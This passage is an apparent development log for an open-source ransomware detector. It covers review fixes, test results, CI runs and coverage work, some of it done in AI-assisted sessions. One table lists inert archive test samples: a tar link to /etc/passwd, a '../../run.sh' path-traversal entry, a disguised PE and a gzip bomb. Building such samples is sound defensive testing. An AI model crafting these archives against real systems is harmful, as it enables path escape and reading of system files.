Branch from the review branch at `f245efe`, independent of parts 4.1 to 4.3. Each fix began
with a test that failed on the code before it:

| Finding | Commit | Before | After |
|---|---|---|---|
| CR-11 | `e8e4376` | `virustotal_api_url` read nowhere; the lookup, upload, large-file upload URL and analysis poll wrote `https://www.virustotal.com` in full | setting removed (no environment variable set it); every call built from `engine.external.VT_API`; a test points it at a stand-in and checks all four calls |
| CR-14 | `a44b130` | `quarantine` and `keystore` folders 0755 | 0700 on POSIX; a 0755 folder from an older install is tightened on first use |
| CR-19 | `c09fe98` | SIGTERM ended `--background` without a log line or the `finally` (in the test it killed pytest, exit 143) | handled like Ctrl+C: "stopped by the service manager (SIGTERM)", monitor, watcher and job threads stopped, previous handler restored; Windows unchanged |
| CR-21 | `e9af950` | real uvicorn server, 2 spare workers, SIGTERM: 2 `aegis_worker_*` folders left | FastAPI lifespan shutdown closes the service: 0 left (same real check); `atexit` kept as a fallback |
| CR-22 | `fc45091` | first capabilities answer kept for the process's life | dropped after a call that cannot reach intel (unreachable until the 30 s retry) and asked again after 300 s |
| CR-30 | `7f65323` | `inf`, `1e400`: `OverflowError` out of the save handler; a saved `permalink` opened unchecked; "Show in folder" of `imap://` opened `imap:/...`; `import_hash_database` on a fresh home: no such file `...csv.tmp` | refused with the number-field message (also `nan`); only `https://www.virustotal.com/` links (otherwise no button); no button for a non-local result; the folder is created (16 cases, 13 failed before) |
| CR-36 | `4767b12` | a holder stopped by pid; the Restart Manager start time read but not compared; nothing on POSIX | start time per holder (Linux `/proc` field 22, Windows creation FILETIME by `GetProcessTimes`, otherwise `ps -o lstart`), compared right before the signal; a changed one is skipped: "its pid now belongs to another process (start time changed); not stopped" |

Windows CI on the first push (`829c692`) failed `test_real_windows_holder_is_found_and_terminated` and
`test_a_suspended_writer_really_stops_writing_and_resumes`: the real holder was skipped as reused, and its
name read `thon` for `python`. `RM_UNIQUE_PROCESS.ProcessStartTime` was declared `c_uint64`; it is a
`FILETIME` (two DWORDs, 4-byte aligned), so ctypes padded the structure to 16 bytes instead of 12, the start
time was read from the wrong offset, and every Restart Manager application name lost its first two
characters (that part predates the batch). Fixed in `cb86ea2` with a layout test that runs on every OS
(16 != 12 before).

Corpus of 60 inert files scanned at `f245efe` and at `4767b12`: identical output. Each of the
seven commits on its own: `ruff check .` and `mypy` (70 files) clean, tests collect. Full suite
at `4767b12` (temporary home, LLM off): 2,464 passed, 10 skipped, 0 failed in 10 min 42 s; the
real macOS containment tests suspend a real writer with the start-time check in place. bandit
as in the quality workflow: clean. The Windows `GetProcessTimes` path was not run on this Mac
(CI's Windows jobs run the real Restart Manager test). CHANGELOG `829c692`. Pull request
[#80](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/80), base
`review/code-review-2026-12-07`, not merged: at `cb86ea2` all 12 CI checks passed (Linux, macOS and
Windows, Python 3.9 and 3.12, coverage, lint and types, deployment, dependency audit, corpus); the
Windows jobs ran the real Restart Manager tests with the start-time check.

### Part 4.5: deployment, tools and tests (branch `fix/4.5-deploy-tools-tests`)

Branch from the review branch at `c72f09c`, independent of parts 4.1 to 4.4. Each fix began
with a test that failed on the code before it (CR-3 adds tests only):

| Finding | Commit | Before | After |
|---|---|---|---|
| CR-20 | `a533b71` | one `hrd_test_home_*` folder left per run (280 here; one more after a run of the old code) | removed at process exit; the count stayed 280 after a full run |
| CR-37 | `65bb6f3` | Logs page opened with the horizontal view at 0.80 and the last lines below the view | horizontal view at 0, last line visible, also after a new line is appended (opt-in GUI test) |
| CR-31 | `d51e4d6` | stand-in docker: a damaged `analysis-state` archive left that volume empty; volume archives mode 0644; `isolation_check.py` appended `x` to the real `allowlist.txt` when it could | every archive read with `tar -tzf` before anything is stopped (exit 1, "nothing was changed"); each volume unpacked beside its old content, which is removed only once that worked; archives 0600; the write probe is its own file, removed again |
| CR-23 | `c2cc268` | on macOS the tour captured the screen area of the window with another application in front; each run left an `aegis_gui_tour_*` folder | the window held in front (`-topmost`) for each shot; an image is saved only when at least half of it is in the app's colours; the folder removed; the app imported only when the tour runs |
| CR-2 | `fd2718d` | `StarletteDeprecationWarning`: `httpx` with the test client is deprecated | `httpx2` (Python 3.11 and later only, checked on PyPI: 2.18.1 requires >=3.11) in the dev extras and CI installs, `httpx` kept for 3.9 and 3.10; no warning on 3.14 |
| CR-25 | `449347c` | `yara-python` 4.5.4 (still the latest release, no Python 3.14 wheels) fails to build on macOS against OpenSSL 4; undocumented | README gives the build for this architecture against `openssl@3`; new `quality` job `lock-install-macos-py314` installs the lock that way and requires the YARA layer up |
| CR-3 | `6d69845` | `engine/config.py` 81 %, `engine/logs.py` 84 %, `core/tools.py` 84 %, `detectors/fuzzy_hash.py` 83 % | 99 %, 100 %, 97 %, 100 % (the left lines: one Windows branch, one `.env` migration). `core/containment.py` stays 82 %: the rest is Windows code, run by the Windows CI jobs |

Real checks: CR-31 with Docker Desktop on a throwaway compose project (`cr31probe`, the
`aegis-sentinel:4.9.0` image, volumes removed afterwards): backup archives `-rw-------`; a
good backup restored the old content after a change; a truncated `content.tar.gz` stopped
the restore with exit 1 before the stack was touched and the volumes unchanged. CR-23: a
local tour saved 10 screenshots, each of the app window (the macOS Dock shows at the bottom
edge of a full-height window), and left no folder. CR-25: the README command built
`yara-python` 4.5.4 in a fresh Python 3.14.2 venv, linked to `openssl@3`, and a rule compiled.

Corpus of 60 inert files scanned at `c72f09c` and at `6d69845`: identical output. Each of the
seven commits on its own: `ruff check .` and `mypy` (70 files) clean, tests collect. Full suite
at `6d69845` (temporary home, LLM off, `httpx2` installed in the project venv): 2,484 passed,
11 skipped (the new opt-in GUI tour test), 0 failed; coverage 93.12 %. bandit as in the quality
workflow: clean. CHANGELOG `53d4a43`. Pull request
[#81](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/81), base
`review/code-review-2026-12-07`, not merged: at `53d4a43` all 13 CI checks passed (Linux, macOS and
Windows, Python 3.9 and 3.12, coverage, lint and types, deployment, dependency audit, corpus, and the
new `lock-install-macos-py314`, where `yara-python` 4.5.4 built from source on Python 3.14 and the
YARA layer read `up` with 5 rule files).

### Part 5.1: tar and gzip unpacking, CR-4 (branch `dev/5.1-tar-gz-unpack`)

Branch from the review branch at `e3c51fb`, independent of the Stage 4 pull requests. The
22 tests of the new `tests/test_tar_gz_archives.py` were written first and failed on the code
before the change. The `.tar`, `.tgz`, `.tar.gz` and `.gz` formats were added to the archive
layer, with the same limits and name checks as the other formats. One gap was found while
writing it and fixed in the same commit. `tarfile` reads a PAX or GNU long-name header whole,
at its declared size, so every read is capped at 8 MB, and reads and seeks are capped at the
budget plus header room. An entry of an unknown type counts against the budget.

Before and after, inert samples scanned in-process (LLM off), risk score and `scan_status`:

| Sample | `e3c51fb` | `48b128e` |
|---|---|---|
| clean-docs.tar | 0 complete | 0 complete |
| clean-docs.tgz | 0 unsupported | 0 complete |
| notes.txt.gz | 0 unsupported | 0 complete |
| disguised-pe.tar.gz (a PE named `invoice.pdf`) | 0 unsupported | 100 complete |
| double-ext.tar (`invoice.pdf.exe`) | 0 unsupported | 100 complete |
| report.pdf.gz (a gzipped PE) | 0 unsupported | 100 complete |
| escaping-link.tar (a link to `/etc/passwd`) | 0 unsupported | 80 partial |
| slip.tar (`../../run.sh`) | 0 unsupported | 80 partial |
| zeros.bin.gz (8 MB of zeros) | 0 unsupported | 60 partial (bomb) |
| internal-link.tar (an ELF library and a link to it) | 0 unsupported | 35 complete (program in an archive, as for ZIP; the link is not flagged) |
| zip-in-tgz.tgz (a script in a ZIP in a tgz) | 0 unsupported | 35 complete |

Corpus of 60 inert files scanned at `e3c51fb` and at `48b128e`: identical output. Each of the
two commits on its own: `ruff check .` and `mypy` (70 files) clean, and 2,473 tests collect.
Full suite at `48b128e` (temporary home, LLM off): 2,464 passed, 10 skipped, 0 failed. Total
coverage with `--cov=.` was 89.23 %. That figure counts the tests themselves and is not the
93 % project figure. bandit as in the quality workflow: clean. Pull request
[#83](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/83), base
`review/code-review-2026-12-07`, not merged.

PR #83 CI: 11 of 11 checks green.

### Part 5.2: profiler time precision, CR-5 (branch `dev/5.2-profile-precision`)

Branch from the review branch at `9d1031a`. The new test
`test_short_layer_times_are_not_rounded_away` in `tests/test_profile_tool.py` uses a fake
0.4 ms clock. It failed before the change (every layer was 0.0) and passes after.
`tools/profile_layers.py` now keeps times to the microsecond in its result and prints layer
and file times in milliseconds. Shares are computed from the unrounded values. No detection
code changed.

Before and after, the 60-file inert corpus, one run each on the same machine (LLM off):

| | `9d1031a` | `f24126e` |
|---|---|---|
| Total | 0.32 s | 0.301 s |
| Layers shown as `0.00 s` | 15 of 22 | 0 of 22 |
| prompt-guard | 0.10 s, 37.0 % | 93.0 ms, 32.7 % |
| yara | 0.07 s, 25.9 % | 66.4 ms, 23.4 % |
| ml | 0.04 s, 14.8 % | 42.5 ms, 15.0 % |
| relationships | 0.01 s, 3.7 % | 4.5 ms, 1.6 % |
| fuzzy | 0.00 s, 0.0 % | 4.4 ms, 1.5 % |
| sandbox (smallest) | 0.00 s | 0.1 ms |
| Slowest file | 0.03 s | 28.5 ms |

Timings vary a little between runs (an earlier run had 16 layers at `0.00 s`). Each of the
two commits (`f24126e` code and test, `10beafb` changelog) on its own: `ruff check .` and
`mypy` (70 files) clean, and 2,453 tests collect. Full suite at `10beafb` (temporary home,
LLM off): 2,444 passed, 10 skipped, 0 failed. bandit as in the quality workflow: clean. Pull
request [#84](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/84),
base `review/code-review-2026-12-07`, not merged.

PR #84 CI: 10 of 11 checks green when part 5.3 was recorded; macOS Python 3.12 still running.

### Part 5.3: alert outbox hardening, A5 (branch `dev/5.3-outbox-hardening`)

Branch from the review branch at `e9af370`. The outbox items of register section 4. The
25 tests of the new `tests/test_outbox_hardening.py` were written first; 14 failed on the
old code, and 11 lock what must stay (temporary failures are still retried).

| Case | `e9af370` | `0307df3` |
|---|---|---|
| Webhook 400, 404, 410, 413 | retried for 24 h | that part removed, ERROR `alert_rejected`, metric `webhook_rejected` |
| Intel 403 (no e-mail settings), 422 | retried for 24 h | that part removed, metric `email_rejected` |
| Webhook 401, 403, 408, 409, 425, 429, 5xx; intel 401, 5xx, unreachable | retried | retried (unchanged) |
| Intel 429 | growing pause, up to 1 h | 30 s each time |
| Waiting alerts | no limit | `OUTBOX_MAX_PENDING` 10,000; beyond it not queued, logged, metric `<channel>_not_queued` |
| Clock set back 12 h after a failed send | retry due in 12 h | due at once |
| Clock set back more than the maximum age | kept until the clock catches up | expired |
| `.alert.*.tmp` 2 h old / fresh | both kept | old one removed, fresh one kept |
| Existing `OUTBOX_DIR` at 0755 | changed to 0700 | stays 0755; `pending/` and `sent/` 0700 |

Corpus of 60 inert files at `e9af370` and at `ecc33d9`: identical. Each of the two commits
on its own: `ruff check .` and `mypy` (70 files) clean, and 2,477 tests collect. Full suite
(temporary home, LLM off): 2,468 passed, 10 skipped, 0 failed. bandit: clean. Pull request
[#85](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/85), base
`review/code-review-2026-12-07`, not merged.

Count correction (2026-12-09): the full-suite figures first written for parts 5.1, 5.2 and
5.3 (2,446, 2,427 and 2,450 passed, 9 skipped) were counted from pytest's progress lines.
One test's local HTTP server prints a log into that output and cuts some progress lines, so
those counts missed 18 passed tests and 1 skip. Counted again including the cut lines, and
checked against pytest's own summary line where it was printed (5.3): 5.1 2,464 passed,
5.2 2,444 passed, 5.3 2,468 passed, each with 10 skipped and 0 failed (exit code 0 in every
run). The figures above are corrected, and so are the pull request texts.

### Part 5.4: unsendable API tokens; proxy cap from the upload limit, A5 (branch `dev/5.4-api-token-proxy-cap`)

Branch from the review branch at `bf2d1b2`. The 31 tests of the new
`tests/test_api_token_proxy_cap.py` were written first; 24 failed on the old code. A real
build of the proxy image then showed that `.dockerignore` left the new script out of the
build context; that was fixed and one more test (it fails without the fix) added.

| Case | `bf2d1b2` | `6bb2a85` |
|---|---|---|
| `AEGIS_API_TOKEN` or `AEGIS_INTEL_TOKEN` with a non-ASCII letter, a space, a tab or a newline | service starts, every request 401 | refused at start-up, naming the characters |
| Proxy cap, `AEGIS_API_MAX_UPLOAD_MB` unset | 51 MiB | 51 MiB (53,477,376 bytes from `caddy adapt`) |
| `AEGIS_API_MAX_UPLOAD_MB=100` | proxy 413 at 51 MiB, not counted by the API | 101 MiB (105,906,176 bytes) |
| `AEGIS_API_MAX_UPLOAD_MB=10.5` | 51 MiB | 11 MiB (11,534,336 bytes) |
| `AEGIS_API_MAX_UPLOAD_MB=fifty` | n/a | proxy stops, message, exit 64 |
| Kubernetes proxy container | no copy of the setting | `configMapKeyRef` to `aegis-analysis-config`; `kubectl kustomize` resolves the hashed name |

Docker 29.9.3: the proxy image built from this branch ran as user 10003 with a read-only
root, all capabilities dropped and a throwaway self-signed certificate, and logged "server
running"; the container and image were removed. Each of the two commits on its own:
`ruff check .` and `mypy` (70 files) clean, and 2,483 tests collect. Full suite (temporary
home, LLM off): 2,474 passed, 10 skipped, 0 failed (pytest's summary line). bandit: clean.
Pull request [#86](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/86),
base `review/code-review-2026-12-07`, not merged.

PR #85 CI: 11 of 11 checks green. PR #86 CI: the first run failed on Windows (16 tests of
the proxy start script call `/bin/sh`, which the Windows runners do not have); `f1aee06`
skips them on Windows, where the proxy never runs (it is a Linux container). PR #84: the
macOS Python 3.12 job was cancelled three times because no runner took it (no step ran);
it was re-run by hand.

### Part 5.5: CI on Python 3.13 and 3.14; monthly lock-refresh pull request, A6 (branch `dev/5.5-ci-new-pythons`)

Branch from the review branch at `08ecb3d`. The 8 tests of the new
`tests/test_ci_new_pythons_and_lock_refresh.py` were written first; 6 failed before the
change.

| Check | Result |
|---|---|
| PyPI files of every pin in `requirements.lock`, Linux x86_64 | no wheel only for `python-tlsh` 4.5.0 (3.13, 3.14) and `yara-python` 4.5.4 (3.14); both have a source release |
| `pip install --require-hashes -r requirements.lock` in Docker `python:3.13`, `linux/amd64` | exit 0 (3.13.18); `yara` 4.5.4 compiles a rule, `tlsh` imports |
| The same in `python:3.14`, `linux/amd64` | exit 0 (3.14.11); same imports |
| `tools/refresh_locks.py --upgrade` into a scratch folder | exit 0; 35 pins of `requirements.lock` would change; pip-audit: no known vulnerability; tracked locks unchanged |
| The `propose` job's script against a local bare repository and a stand-in `gh` | pushed `deps/lock-refresh` changing only the four locks; a failing `gh pr create` gave the warning |
| `lock-refresh` on GitHub | not run: `workflow_dispatch` starts only workflows on the default branch |

Each of the two commits (`4d6e157`, `a4e5a7f`) on its own: `ruff check .` and `mypy` (70
files) clean, and 2,460 tests collect. Full suite: 2,451 passed, 10 skipped, 0 failed
(pytest's summary line). bandit: clean. Pull request
[#87](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/87), base
`review/code-review-2026-12-07`, not merged.

### Part 5.7: coverage inside scan workers; tests for the weakest modules, A1 (branch `dev/5.7-worker-coverage-claude-duet`, Claude Duet test run)

Linux container (Ubuntu 24.04, x86_64, 4 CPUs, 15 GiB, as root), Python 3.12.3 venv from
`requirements.lock` plus the coverage job's test packages (coverage 7.18.0). 7-Zip, unar,
zbar, Tk and xvfb as in the CI coverage job. Command, from a checkout with no `.env`:
`xvfb-run -a python -m pytest -p no:cacheprovider -q -rfE -rs --tb=short -o
faulthandler_timeout=300 --ignore=tests/test_fuzz_parsers.py --deselect
tests/test_workers.py::test_memory_limit_stops_runaway_allocation --cov tests` with
`LLM_PROVIDER=none`, `RUN_GUI_TESTS=1` and `COVERAGE_FILE` set to an absolute path. A
scratch pytest plugin, not committed, counted the workers started and those stopped by
SIGKILL while alive.

Configuration committed (`pyproject.toml`, `quality.yml`): `concurrency =
["multiprocessing", "thread"]`, `parallel`, `sigterm`, `core = "sysmon"` (with
`disable_warnings = ["no-sysmon"]`); the CI coverage job sets `COVERAGE_FILE` to an absolute
path and runs `coverage combine --append` (when worker files are left), `coverage report` and
`coverage xml` after pytest. Two deviations from the 5.7 prompt, both measured:

- `"thread"` stays next to `"multiprocessing"`: coverage.py traces threads only when
  `"thread"` is listed or the list is empty, so `["multiprocessing"]` alone would drop code
  run in threads.
- `core = "sysmon"`: with the C tracer a spawned worker took 11.4 to 12.5 s to start instead
  of 1.5 to 2.0 s (2.0 s with sysmon), and six wall-clock tests of the worker limits failed
  (17.4 to 17.5 s against a 10 s bound): the four `test_a_stall_the_worker_cannot_bound_keeps_the_static_verdict`
  cases in `tests/test_sandbox_provisional.py` and the two
  `test_a_stalled_service_keeps_the_static_verdict` cases in `tests/test_slow_layer_deadline.py`.
  With sysmon they passed in 7.9 to 8.6 s. Python 3.9 to 3.11 have no `sys.monitoring` and
  fall back to the C tracer; CI measures coverage on 3.12 only.

| Run | Result |
|---|---|
| Before, main process only (the old settings) | 2,641 passed, 86 skipped, 0 failed; 93% (15,789 statements, 1,108 missed); 909 s |
| Before, workers with the C tracer | 2,635 passed, 6 failed (above), 86 skipped; 1,065 missed; 2,221 s |
| Before, workers with sysmon (the new test files ignored) | **2,641 passed, 86 skipped, 0 failed; 93.25% (1,065 missed)**; 858 s |
| After, workers with sysmon, all tests | **2,708 passed, 86 skipped, 0 failed; 94.43% (880 missed)**; 844 s |

Skips (86): 73 `kubectl not installed` (`tests/test_kubernetes.py`; the GitHub Ubuntu runners
have kubectl), 2 real Job Object, 1 each for Restart Manager, icacls, box-js, OpenCV, the
Tesseract and poppler tools, real libproc, the macOS audit-token API, macOS descendant
discovery, the real macOS watchdog, and 2 POSIX-permission tests that cannot hold as root.
The regression corpus test passed in every run (no product code changed).

Workers measured (before / after run with sysmon): 199 started; 118 / 119 were stopped by
SIGKILL while alive and wrote no coverage data: 33 at the scan time limit, 1 at the memory
limit, 3 after an invalid reply, 36 that were not ready or had stopped answering, 3 by
`wait_ready`, 36 / 37 by `_shutdown` when they did not exit within its 2 s join, and 6 others
(tests stopping a worker directly, `close()`, a rejected final reply). In the
main-process-only run `_shutdown` killed 6, so with measured workers about 30 more lose their
data at the end: more worker code may run than the figure shows (5.7b). 10 more were already
dead when killed. No `.coverage.*` file was left after any run.

Modules whose numbers the workers change (main process only, then with workers):
`engine/workers.py` 92 to 62 missed (90.27% to 93.45%), `detectors/scoring.py` 25 to 16
(93.46% to 95.81%), `core/sandbox.py` 10 to 7, `engine/layers.py` 5 to 4.

The lowest six with workers measured were `engine/helper_processes.py` 68.38%,
`core/containment.py` 80.63%, `detectors/qr_scanner.py` 85.02%, `engine/fsutil.py` 85.37%,
`detectors/macos_packages.py` 87.07% and `detectors/container_extractor.py` 88.02%. The
older list (`core/http.py` 31%, `detectors/macro_analysis.py` 58%, `engine/validation.py`
76%) was stale: 89.86%, 100% and 96.83% before this part. New tests (67, synthetic
inputs and stand-ins only; nothing signalled, sent or downloaded):

| Module | Statements | Missed, before to after | Coverage |
|---|---|---|---|
| `engine/helper_processes.py` | 117 | 37 to 4 | 68.38% to 96.58% |
| `core/containment.py` | 542 | 105 to 32 | 80.63% to 94.10% |
| `detectors/qr_scanner.py` | 247 | 37 to 16 | 85.02% to 93.52% |
| `engine/fsutil.py` | 41 | 6 to 0 | 85.37% to 100% |
| `engine/scanner.py` | 344 | 40 to 2 | 88.37% to 99.42% |
| `core/http.py` | 138 | 14 to 0 | 89.86% to 100% |

Test files: `test_helper_processes_libproc.py` (macOS libproc over a fake library),
`test_containment_windows_ctypes.py` (Toolhelp, suspend and terminate, start times, Restart
Manager over fake DLLs), `test_qr_edges.py`, `test_fsutil_errors.py`, `test_scanner_edges.py`,
`test_http_edges.py`, `test_ci_worker_coverage.py` (guards the settings above). No test
exposed a bug; no xfail, no new CR finding. Lowest after: `detectors/macos_packages.py` 87.07%,
`detectors/container_extractor.py` 88.02%, `api/intel.py` 88.56% (its uncovered `main()` is an
entry point, left to 5.8), `core/quarantine.py` 89.07%.

`ruff check .` clean; `mypy` no issues in 99 files; bandit `-ll` clean. Once, a mistyped
command started the full suite without the two local exclusions (the runaway-memory test
and `tests/test_fuzz_parsers.py`) for up to 10 minutes on this 15 GiB container; it was
stopped and its result discarded.

CI on `4deef33` (PR #93): 14 of 14 jobs green, among them tests on Ubuntu, Windows and macOS (3.9 to 3.14), the regression corpus and the deployment check. The coverage job (quality run 48828515735) passed: 2,802 passed, 11 skipped; 94.53% with workers measured (15,789 statements, 863 missed; `engine/workers.py` 93.55%). No worker data file was left for `coverage combine`. The job's existing annotation filter also marks the line saying the 85 % requirement was *reached* as an error; it is not a failure.

### Part 5.7b: the workers killed at shutdown; tests for three more modules, A1 (branch `dev/5.7b-worker-coverage-rest-claude-duet`, Claude Duet test run)

Same platform, venv and command as part 5.7 (Linux, Python 3.12.3, coverage 7.18.0, sysmon
core). The branch is cut from the 5.7 branch; no product code, configuration or workflow
changed: the diff is tests and docs only.

**The workers killed by `_shutdown`.** The 22 test files that start workers were run twice
with a scratch plugin (not committed) recording each worker `_shutdown` killed: with the old
main-process-only settings, 1 kill; with workers measured, 24. Every one of the 25 was 2.0 s
old (exactly `_shutdown`'s join), not ready and not scanning. They are the replacement
workers `_replace` starts after a worker is stopped at a limit, started even when no file is
left: the pool shuts down at once and the replacement is still importing modules when the
join ends. Measured, a worker needs about 2 s to start, so it misses the join and is killed
with SIGKILL. Such a worker has run only start-up code that every other worker runs too,
so the coverage figure loses nothing that matters. Not starting a replacement when nothing
is pending would change `engine/workers.py` (product code): recorded as a question for the
owner in HANDOFF, not changed. The diagnostic runs covered only those 22 files, so their
totals (57.93% and 59.00%) fall below the 85% gate; they were not gate runs.

| Run | Result |
|---|---|
| Before (the 5.7 "after" run) | 2,708 passed, 86 skipped, 0 failed; 94.43% (880 missed) |
| After, all tests | **2,788 passed, 86 skipped, 0 failed; 95.10% (774 missed)**; 845 s |

| Module | Statements | Missed, before to after | Coverage |
|---|---|---|---|
| `detectors/macos_packages.py` | 294 | 38 to 3 | 87.07% to 98.98% |
| `detectors/container_extractor.py` | 993 | 119 to 84 | 88.02% to 91.54% |
| `core/quarantine.py` | 375 | 41 to 5 | 89.07% to 98.67% |

New tests (80, generated inputs and stand-ins only): `test_macos_packages_edges.py` (26:
compressed streams, pbzx, cpio, XAR, DMG trailer, the 7-Zip member wrapper over a stand-in
process), `test_quarantine_edges.py` (22: keys, ids, refused files, seven kinds of damaged
vault file, a restore that does not match), `test_container_extractor_edges.py` (32: member
names, the bounded tar stream, RAR discovery and RAR members over a stand-in `rarfile`, ZIP
member errors, limits). No test exposed a bug; no xfail, no new CR finding. What
`container_extractor.py` still misses is mostly the 7z, ISO and real-RAR extraction paths.
Lowest after: `api/intel.py` 88.56% (its `main()` is an entry point, left to 5.8),
`engine/own_temp.py` 89.66%, `core/canary.py` 90.10%.

`ruff check .` clean; `mypy` no issues in 99 files; bandit `-ll` clean. While the 22-file
diagnostic runs were going, short module runs (a few seconds to 2.5 minutes) ran next to
them; the diagnostic runs' results are counts of kills, not pass or fail evidence.

**CI on draft PR #94** (head `910a1b6`): 14 of 14 checks green. The coverage job: 2,882
passed, 11 skipped; 95.21% combined (gate 85%). The two Windows test jobs first failed only
on the RAR codec probe test, which assumed no 7-Zip was found; on those runners discovery
finds the real 7-Zip, so the test now expects the path discovery chose (nothing is run).
`lock-install-macos-py314` got no macOS arm64 runner twice ("not acquired"); the
rerun-unstarted workflow re-ran it and the third attempt passed.

### Part 5.8: end-to-end tests from the Stage 2 drivers, A3 (branch `dev/5.8-e2e-tests-claude-duet`, Claude Duet test run)

The Stage 2 driver scripts were never committed (brief section 6), so the tests are
rebuilt from the evidence recorded for parts 2.1, 2.2, 2.11, 2.14 and 2.15. Tests and
docs only: no product code, configuration, workflow, rule or weight changed. Branch
cut from the 5.7b branch; draft PR #95 with the 5.7b branch as base.

Each test starts a real entry point (`RansomwareScanner.py` or `python -m api.server`)
in a child process, with HOME and USERPROFILE in a temporary folder, the null keyring,
`LLM_PROVIDER=none` and no external service. Inputs are the synthetic regression
corpus (`build_corpus`) and generated inert files. Every setting named in
`.env.example` is removed from the child's environment. The tests skip when the
checkout has a `.env` (`tests/e2e_support.py`): entry points read it, and the first run
may move its secrets to the keyring and rewrite it. They ran here from a detached
worktree with no `.env`; in the main checkout (which has one) all 19 skip.

| File | Stage 2 part | Tests | Checks |
|---|---|---|---|
| `tests/test_e2e_cli.py` | 2.1, 2.11 | 9 | `--version`; `--capabilities` (22 layers; `llm`, `virustotal`, `sandbox` not up, each with a reason); `--scan-file --jsonl` on `notes.txt`, `setup.exe`, `parcel.zip`, `lure.eml` equal to `EXPECTED` and valid against the schema, report written; a benign HTML page `Clean`, `complete`, no layer errors; `--quarantine` (original removed, `HRDQV1`, no plaintext, metadata SHA-256, private files), `--list-quarantine`, `--restore` beside a newer file, a flipped bit refused (exit 1), an unknown id (exit 1), a missing file (exit 1); `--export-key` (a short passphrase refused, `HRDQK1`, raw key not inside, private file), `--import-key` with a wrong passphrase (exit 1) and the right one, then `--restore --restore-to` in a second home with the same SHA-256 |
| `tests/test_e2e_folder_scan.py` | 2.2 | 3 | `--scan-now --jsonl` over three overlapping `SCAN_DIRECTORIES`: no path twice, the 13 corpus results equal to `EXPECTED`, an Arabic-named copy scanned like its original, an excluded extension not scanned, text and JSON reports written, every record valid; `AUTO_QUARANTINE=off` moves nothing; `high` moves exactly the High and Critical files, and the vault SHA-256 values equal the sources' |
| `tests/test_e2e_api.py` | 2.15 | 6 | `/health` and `/ready` 200 without a token (`/ready` only `{"ready": true}`; more with the token); `/version`, `/schema`, `/metrics` 401 without or with a wrong token, 200 with it; `/scan` answers 401 after 1 KB of a 900 KB upload with no or a wrong token, 413 after 1 KB of a 3 MiB upload with or without the token, 401 for 1.1 MB with no token and 413 "larger than 1 MB" with it; six corpus files over HTTP equal to `EXPECTED`, `file_name` and `file_path` the upload's name, no `aegis_api_` path, valid records |
| `tests/test_e2e_monitor.py` | 2.14 | 1 | `--background` with `WATCH_DIRS` and a 1 s settle time: a new file scanned once; a touch not rescanned; a rename rescanned under the new name; a content change rescanned (`Clean`); a file written in three parts scanned once, whole; a `.tmp` file not scanned; SIGTERM logs "stopped by the service manager" (POSIX; CR-19) |

The API test first sent the large uploads whole; the server answers early and closes,
so the client sometimes saw a connection reset instead of the status (1 run in 3). The
uploads over the cap and without a token now send the headers and 1 KB, as the part
2.15 driver did; 15 runs after that passed. Limits that are not under test (lockout,
rate) are set high for the test server, so the wrong-token probes cannot lock it.

| Run (Linux, Python 3.12.3, worktree, same command as part 5.7) | Result |
|---|---|
| Before (the 5.7b "after" run) | 2,788 passed, 86 skipped, 0 failed; 95.10% (774 missed) |
| After | **2,807 passed, 86 skipped, 0 failed; 95.10% (774 missed)**; 961 s |
| The new files alone, in the worktree | 19 passed: CLI 49 s, folder scan 19 s, API 11 s, monitor 35 s |

Coverage does not move: the entry points run in child processes that coverage does
not follow. What these tests add is the behaviour of the real entry points together,
not line coverage. No test exposed a bug; no xfail, no new CR finding. `ruff check .`
clean; `mypy` no issues in 99 files; bandit `-ll` clean.

Note on parts 5.7 and 5.7b: their full-suite runs used the main checkout, which has a
`.env`, and existing tests (`test_cli_inputs.py` and others) start the CLI from it.
The file's modification time predates every run (it was not rewritten). This part's
runs use a worktree without it.

**CI on draft PR #95** (code head `0de1f4a`): 14 of 14 checks green on the first attempt.
None of the 19 end-to-end tests skipped in any job: Linux 3.9 2,889 passed, 19 skipped;
macOS 3.12 2,823 and 85; macOS 3.9 2,817 and 91; Windows 3.12 2,772 and 136; Windows 3.9
2,766 and 142. The coverage job: 2,901 passed, 11 skipped; 95.21% combined (gate 85%).

### Part 5.9: skip script-marker searches that cannot match, D1 (branch `dev/5.9-layer-speed-claude-duet`, Claude Duet test run)

Branch cut from the 5.8 branch (`fedd979`); draft PR #96 with the 5.8 branch as base.
One product change, in `detectors/script_analysis.py` (`1de2992`): each script marker
pattern used to search the whole text, one full pass per pattern on a large script. The
words every match of a pattern needs are now read from the pattern's own parse tree;
on ASCII text that holds none of them (lower-case comparison) the search is skipped.
Non-ASCII text, and patterns with no such word or a shape the reader does not handle,
are always searched, so a skipped search is one that could not have matched. No weight,
threshold, rule, pattern or inspection limit changed. 21 tests in
`tests/test_script_precheck.py` compare the pre-check with the real search on generated
texts (including the non-ASCII letters that IGNORECASE folds onto ASCII ones) and on
whole analyses, and check that a skipped search is never run. Commit `34647b9` shortened
their parametrized test ids: the first CI run failed on Windows Python 3.9 only, because
an id was too long for the test-id environment variable.

Checked again by a second Claude Duet session (Linux container, Ubuntu 24.04, x86_64,
Python 3.12.3 venv from `requirements.lock` plus the coverage job's test packages; inputs
built outside the repository, as for part 5.10):

| Check | Before (`fedd979`) | After (`34647b9`) |
|---|---|---|
| 552 files (regression corpus, `fp_examples`, `sy_examples`, the 5.10 examples, `tests/data`, 468 benign files from the container): verdict, risk, status, indicators, YARA rules | | identical for all 552 |
| The same 552 files through `ScriptAnalyzer.analyze_file`, whole result compared as JSON | | identical for all 552 |
| A synthetic 3.2 MB PowerShell file (40,000 `Get-ChildItem` lines), script layer, two runs | 1.49 s, 1.49 s | 0.42 s, 0.43 s |

| Run (worktree with no `.env`, same command as part 5.7) | Result |
|---|---|
| Full suite on `34647b9` | **2,828 passed, 86 skipped, 0 failed**; 799 s |
| `ruff check .` / `mypy` / bandit `-ll` | clean / no issues in 99 files / no medium or high finding |

The command's `--cov tests` measures the test files together with the code, so this run's
total (72%) is not comparable with the code-only figures above; the CI coverage job below
gives the code-only figure. The 86 skips are the same as part 5.7's.

**CI on draft PR #96** (head `34647b9`): 14 of 14 checks green on the first attempt.
